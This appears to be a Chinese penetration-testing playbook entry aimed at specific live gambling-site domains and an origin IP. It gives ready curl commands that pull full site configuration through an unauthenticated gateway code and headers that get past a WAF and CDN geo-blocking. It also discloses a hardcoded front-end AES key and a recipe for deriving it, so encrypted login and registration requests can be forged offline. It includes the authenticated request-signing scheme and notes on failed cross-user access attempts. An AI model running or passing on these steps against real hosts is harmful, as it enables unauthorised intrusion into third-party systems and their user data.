# C7 盘口 sbin 网关业务码 03A08 未授权读取全量站点配置

## 前置条件
- 目标为 C7 系盘口（H5 前端 jkid 业务码体系，静态 bundle 路径形如 /c7/h5_static/js/index-*.js）。
- 03A08 本身无需账号 / token / Cookie / 签名头。
- 必须 POST 到 `/sbin`（同栈 `/api/sbin` 是错误路径，返回 code=0 ERROR 004）。
- 已确认命中且共享同一后端/同一用户库的两个域族（跨域互认证据见下文）：
  - **bltenglong 域族**（四域同栈，回显完全一致）：主域 https://beidng2h.bltenglong.com（直连 149.30.163.227:52021）、备用 https://beinv2h.dfeoja.com 、https://beicn2h.wypjl.com 、https://beicn2h.appdianbo.com。此族过 WAF：浏览器 UA + `sign-device: h5`，无需 XFF。
  - **mcglzx 域族**（例：https://wsc7rk.mcglzx.com）：同后端同用户库；根路径 / 被长亭 SafeLine 403，必须打 /sbin、/src 等具体路径；需国内 XFF（`X-Forwarded-For: 223.5.5.5`）绕 CDN 地域限制；实测浏览器 UA + XFF 即可过（本域未带 sign-device: h5 也返全量）。

## 复现命令
```bash
# bltenglong 域族
curl -k --noproxy '*' -X POST "https://beidng2h.bltenglong.com/sbin?jkids=03A08" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  -H "sign-device: h5" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data 'jkid=03A08&jkparam=%7B%7D'

# mcglzx 域族（多一个国内 XFF，实测无需 sign-device）
curl -sk --noproxy '*' -X POST "https://wsc7rk.mcglzx.com/sbin?jkids=03A08" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
  -H "X-Forwarded-For: 223.5.5.5" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data 'jkid=03A08&jkparam={}'
```

## 判据（怎么算成立）
- HTTP 200，Content-Length 约 16001，body `{"root":{"code":"1","message":"","result":[...]}}`，
  result[0] 含 banners（广告图+外链）/ games（全部彩种游戏）/ activities / notice /
  rewards_ranking（排行榜奖品+跳转）/ 用户等级 / 红包图等全量首页配置。
- 阴性对照（两族各验一条，排除统一兜底假阳性）：
  - bltenglong 族：同参数打 `/api/sbin?jkids=03A08` → 200 `{"root":{"code":"0","message":"ERROR 004","result":[]}}`。
  - mcglzx 族：同参数随机业务码 `jkids=99Z99` → 200 `{"root":{"code":"0","message":"ERROR 002","result":[]}}`。
  - 若随机码也返回 code:1，说明是兜底页，本判定不成立。

## 跨域同用户库 / 同后端（mcglzx 族实测，2026-11-03）
- 在 bltenglong 族注册的账号在 mcglzx 族 01A01 登录成功：返回**同一 uid（28704511）、同一 qiliao_info.tenantId=31** → 两个域族共享同一用户库与租户配置，拿下任一域即覆盖整个站群登录面。
- 01A01 登录报文加密：AES-256-CBC，key=SHA256(APP_PWD=49KdgB8_9=12+3hF)，全零 IV，Pkcs7，base64；
  jkparam=`{"is_encryption":"1","username":"<AES(用户名)>","password":"<AES(密码)>","device":"h5","channel":"1_2","is_cloud":""}`
  （本次验证所用为渗透自注册测试账号，凭据已脱敏 <REDACTED>，复现时在目标自行注册即可）。
- 登录响应回发 `sign_token` / `sign_password`（同 key AES 解密得 16hex 明文）。
- 认证后业务码签名配方（组 HTTP 头，body 同款 jkid/jkparam）：
  `sign-channel: 0` / `sign-device: h5` / `sign-uid: <uid>` / `sign-rst: <毫秒时间戳>` /
  `sign-sign: md5(md5(明文sign_token)+rst)` / `sign-password: <解密后的16hex>` / `sign-version: 897`。
  实测 01F01（用户资料含 money/hashAddress）/04B26/01A20/02A09/04B25/04F12 在 mcglzx 域全部 code:1 返回真实数据。

## 已证否路线（别再走，negative）
- **横向越权**：把 sign-uid 或 jkparam.uid 改成其他 uid（28706380 / 28704512 / 28704435 实测）→
  `{"code":"0","message":"-_-!验证身份失败，请注销后重新登录"}`。服务端将 uid 与 sign_token 绑定并校验上下级关系，靠改头拿他人数据不通。
- **WD 网关探测**：/api/v1/member/index、/api/v1/member/login → C7 风格 `{"code":"0","message":"ERROR 004"}`，mcglzx 域无 WD 网关。

## 伴生情报：前端硬编码 AES 密钥（可离线伪造业务密文）
- 公网静态 bundle（例：/c7/h5_static/js/index-B82RLRt1.js）硬编码 APP_PWD 派生式：
  `ba = atob("RmgzKzIxPTlfOEJnZEs5NA==").split("").reverse().join("")` → `49KdgB8_9=12+3hF`
- 前端 va()/Ia() 加密实现：`SHA256(ba)` 派生 key + AES-256-CBC + 全零 IV。
- 与 NG 盘口完全同串（参见同库 NG 条目：ng-pankou-sbin-business-code-matrix-unauth-and-static-code-t、
  ng-pankou-sbin-01a02-hardcoded-aes-register-captcha-bypass-p）——同厂商 C7/NG 换壳不换密钥，
  拿到一个串可通吃两系，用于离线伪造 01A01 登录 / 06A05 注册等加密 jkid 报文。
- 注意：静态域名与 bundle hash 可能轮换，按特征 grep（`APP_PWD` / `atob(...).split("").reverse()`）在前端静态域下重新定位。

## 与 NG 同款条目的差异（复用时注意）
- 路径：NG 走 `/api/sbin?jkids=`；C7 必须走 `/sbin?jkids=`（/api/sbin 报 ERROR 004）。
- 过 WAF/CDN：NG 需国内 XFF 绕 CDN 地域 403；C7 bltenglong 族无需 XFF 但需浏览器 UA + sign-device: h5 过长亭 WAF；C7 mcglzx 族需国内 XFF（实测未带 sign-device 也可过）。按族备好两套头组合。
- 入口面：NG 单主域；C7 两域族共 5+ 域回显一致，bltenglong 主域可经源站 IP:52021 直连。

## 失败时的常见原因
1. 返回 ERROR 004：路径错（用了 /api/sbin），改打 `/sbin`。
2. 403 / 长亭 WAF 拦截：UA 非浏览器指纹，或缺 `sign-device: h5`（bltenglong 族），换 curl + 完整浏览器 UA。
3. CDN 地域 403（mcglzx 族）：缺国内 XFF，加 `X-Forwarded-For: 223.5.5.5`。
4. 返回 code=0 ERROR 005：服务端已加签名校验，「完全免鉴权」结论失效，本条需降级复核。
5. jkparam 传非空对象失败：保持 `jkparam=%7B%7D`（URL 编码的 {}），该 jkid 对空对象即返全量。

## 证伪条件
- 去掉 sign-device（bltenglong 族）或 XFF（mcglzx 族）后被拦、jkparam 传非空对象即失败、
  或服务端后续返回 ERROR 005（签名校验）→「无需任何凭据」不成立，需复核降级。
- 若 03A08 后续需 Cookie/sign 头才返数据，或跨域登录返回的 uid/qiliao_info 在两域族间分叉
  →「同一后端/同用户库」不成立，本条跨域结论作废。